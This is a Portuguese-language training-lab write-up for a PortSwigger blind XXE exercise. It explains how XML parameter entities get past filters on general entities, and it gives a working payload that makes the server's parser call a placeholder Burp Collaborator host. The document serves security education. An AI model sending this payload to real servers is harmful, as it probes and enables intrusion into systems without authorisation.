# Lab 04 — Blind XXE with out-of-band interaction via XML parameter entities

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/xxe/blind/lab-xxe-with-out-of-band-interaction-using-parameter-entities
**Categoria:** XXE

## Objetivo
Contornar restrições que bloqueiam entidades externas comuns usando entidades de parâmetro (`%`) para causar interação OOB com o Burp Collaborator.

## Vulnerabilidade
Alguns parsers XML bloqueiam entidades gerais (ex.: `&xxe;`) mas permitem entidades de parâmetro (`%xxe;`). Entidades de parâmetro são um mecanismo do DTD projetado para uso dentro de declarações DOCTYPE — parsers mais restritivos as permitem por serem interpretadas como "internas" ao DTD.

## Passos para resolver
1. Verificar que o Lab 03 (entidade regular) não funciona — o servidor bloqueia a resolução.
2. Copiar um subdomínio do Burp Collaborator.
3. Substituir o corpo da requisição `POST /product/stock` pelo payload abaixo.
4. Confirmar a interação no painel do Collaborator.

## Payload
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://SEU-SUBDOMINIO.oastify.com"> %xxe; ]>
<stockCheck>
    <productId>1</productId>
    <storeId>1</storeId>
</stockCheck>
```

## Por que funciona
`%xxe` é declarada como entidade de parâmetro (prefixo `%`) e imediatamente referenciada com `%xxe;` dentro do próprio DOCTYPE. Entidades de parâmetro são processadas durante o parse do DTD, não do corpo XML — por isso contornam filtros que analisam apenas o corpo do documento. O parser tenta resolver o valor da entidade fazendo uma requisição HTTP para o Collaborator.
